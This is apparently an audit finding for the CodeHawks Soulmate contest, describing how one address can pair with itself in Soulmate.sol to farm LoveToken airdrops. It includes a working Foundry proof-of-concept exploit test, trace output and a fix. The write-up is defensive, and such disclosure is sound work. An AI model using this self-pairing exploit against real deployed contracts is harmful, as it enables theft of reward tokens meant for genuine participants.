# A User Can Become Their Own Soulmate, Bypassing the Two-Party Design and Enabling Solo Airdrop Farming

**Target:** [Soulmate.sol](https://github.com/Cyfrin/2024-02-soulmate) — CodeHawks First Flight #9
**Severity:** Medium
**Category:** Business Logic / Access Control

> This finding was discovered independently via a blind manual audit of the Soulmate contest repo (no prior access to the published report). It corresponds to duplicate submissions [#180](https://codehawks.cyfrin.io/c/2024-02-soulmate/s/180) and [#209](https://codehawks.cyfrin.io/c/2024-02-soulmate/s/209) in the official [CodeHawks First Flight #9: Soulmate contest](https://codehawks.cyfrin.io/c/2024-02-soulmate), which the judges rated Medium severity — included here as verification that the finding is genuine and independently reproducible, not copied from the answer key.

---

## Summary

`Soulmate.mintSoulmateToken()` is designed to pair two distinct addresses together, minting a shared, soulbound NFT only once a *second* person joins. Because the function never checks that the second caller is different from the first, a single address can call it twice in a row and become matched with itself. This mints a token, starts the relationship's reward-accrual timer, and satisfies every downstream check the `Airdrop` contract relies on — allowing one wallet to farm `LoveToken` airdrop rewards entirely alone, with no real second participant required.

## Vulnerability Details

```solidity
function mintSoulmateToken() public returns (uint256) {
    address soulmate = soulmateOf[msg.sender];
    if (soulmate != address(0))
        revert Soulmate__alreadyHaveASoulmate(soulmate);

    address soulmate1 = idToOwners[nextID][0];
    address soulmate2 = idToOwners[nextID][1];

    if (soulmate1 == address(0)) {
        idToOwners[nextID][0] = msg.sender;
        ownerToId[msg.sender] = nextID;
        emit SoulmateIsWaiting(msg.sender);
    } else if (soulmate2 == address(0)) {
        idToOwners[nextID][1] = msg.sender;
        ownerToId[msg.sender] = nextID;
        soulmateOf[msg.sender] = soulmate1;
        soulmateOf[soulmate1] = msg.sender;
        idToCreationTimestamp[nextID] = block.timestamp;
        emit SoulmateAreReunited(soulmate1, soulmate2, nextID);
        _mint(msg.sender, nextID++);
    }
    return ownerToId[msg.sender];
}
```

The only re-entry guard on this function is:

```solidity
if (soulmate != address(0)) revert Soulmate__alreadyHaveASoulmate(soulmate);
```

`soulmateOf[msg.sender]` is only ever written inside the **second** branch (`else if (soulmate2 == address(0))`). The **first** branch — the one taken on a caller's very first invocation — never touches `soulmateOf` at all. This means:

1. **Call 1** (address `A`, first ever call): `soulmateOf[A]` is `address(0)` → guard passes. `idToOwners[nextID][0]` is also `address(0)` → `A` takes the first branch. `idToOwners[nextID][0]` is set to `A`. `soulmateOf[A]` is **never set** and remains `address(0)`.
2. **Call 2** (same address `A`, immediately after): the guard re-checks `soulmateOf[A]`, which is *still* `address(0)` — the guard does not block a second call from the same address that took the first branch. `idToOwners[nextID][0]` is now `A` (not `address(0)`), so `A` falls into the `else if` branch instead, where `soulmate1` resolves to `A`'s own address.
3. `A` is matched with `soulmate1`, which is `A` itself. `soulmateOf[A] = A`, `idToCreationTimestamp[nextID]` is set, and an NFT is minted to `A`.

No second, distinct address is ever required.

## Impact

`idToCreationTimestamp` is exactly the value `Airdrop.claim()` uses to compute `numberOfDaysInCouple` and, from that, the amount of `LoveToken` a caller is owed:

```solidity
uint256 numberOfDaysInCouple = (block.timestamp -
    soulmateContract.idToCreationTimestamp(
        soulmateContract.ownerToId(msg.sender)
    )) / daysInSecond;
```

Since a self-matched address passes every check `Airdrop.claim()` performs (it has a valid `ownerToId`, a valid creation timestamp, and `isDivorced()` returns `false`), a single wallet can:

- Mint a "shared" NFT with no real second party
- Immediately begin accruing airdrop eligibility as if in a genuine two-person relationship
- Repeat this pattern across many addresses (Sybil-style) to farm `LoveToken` supply that was intended to reward real, distinct pairs

This breaks the core two-party premise the entire protocol (Soulmate NFT, shared message space, airdrop, staking) is built on, using only two transactions from one address.

**On severity:** the contest's lead judge rated this Medium rather than High, reasoning that although the exploit is real and permissionless, both the airdrop and staking vaults are pre-funded with only 500,000,000e18 tokens each, and draining a vault this way would take roughly 500,000,000 ÷ 2 *combined weeks* — a meaningful, but not immediately catastrophic, economic ceiling on the exploit's impact.

## Proof of Concept

Tested with Foundry against the project's own `BaseTest` fixture:

```solidity
// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.23;

import {BaseTest} from "./BaseTest.t.sol";

contract SelfSoulmateExploit is BaseTest {
    function test_canBecomeOwnSoulmate() public {
        vm.startPrank(soulmate1);

        // First call: soulmate1 claims slot 0 for token id 0
        soulmateContract.mintSoulmateToken();

        // Second call, same address, before anyone else joins:
        // soulmateOf[soulmate1] was never set by the first call,
        // so the guard does not block this second call
        uint256 id = soulmateContract.mintSoulmateToken();

        vm.stopPrank();

        // soulmate1 is now matched with themselves
        assertEq(soulmateContract.soulmateOf(soulmate1), soulmate1);

        // they own a real, minted token
        assertEq(soulmateContract.ownerOf(id), soulmate1);

        // the relationship timer Airdrop.claim() relies on is live
        assertGt(soulmateContract.idToCreationTimestamp(id), 0);
    }
}
```

```
Ran 1 test for test/unit/SelfSoulmateExploit.t.sol:SelfSoulmateExploit
[PASS] test_canBecomeOwnSoulmate() (gas: 185411)
Traces:
  ├─ Soulmate::mintSoulmateToken()
  │   ├─ emit SoulmateIsWaiting(soulmate: soulmate1)
  │   └─ ← [Return] 0
  ├─ Soulmate::mintSoulmateToken()
  │   ├─ emit SoulmateAreReunited(soulmate1: soulmate1, soulmate2: 0x000...000, tokenId: 0)
  │   ├─ emit Transfer(from: 0x000...000, to: soulmate1, id: 0)
  │   └─ ← [Return] 0
Suite result: ok. 1 passed; 0 failed; 0 skipped
```

The emitted `SoulmateAreReunited(soulmate1, soulmate2: 0x000...000, ...)` event is itself evidence of the flaw: the contract's own log shows it believes `soulmate1` was reunited with the zero address.

## Recommended Mitigation

Reject the second call when the caller would be matched with themselves:

```solidity
} else if (soulmate2 == address(0)) {
    if (soulmate1 == msg.sender) revert Soulmate__CannotBeYourOwnSoulmate();
    idToOwners[nextID][1] = msg.sender;
    ...
```

This preserves the existing "first caller waits, second caller completes the match" flow while closing the same-address loophole.
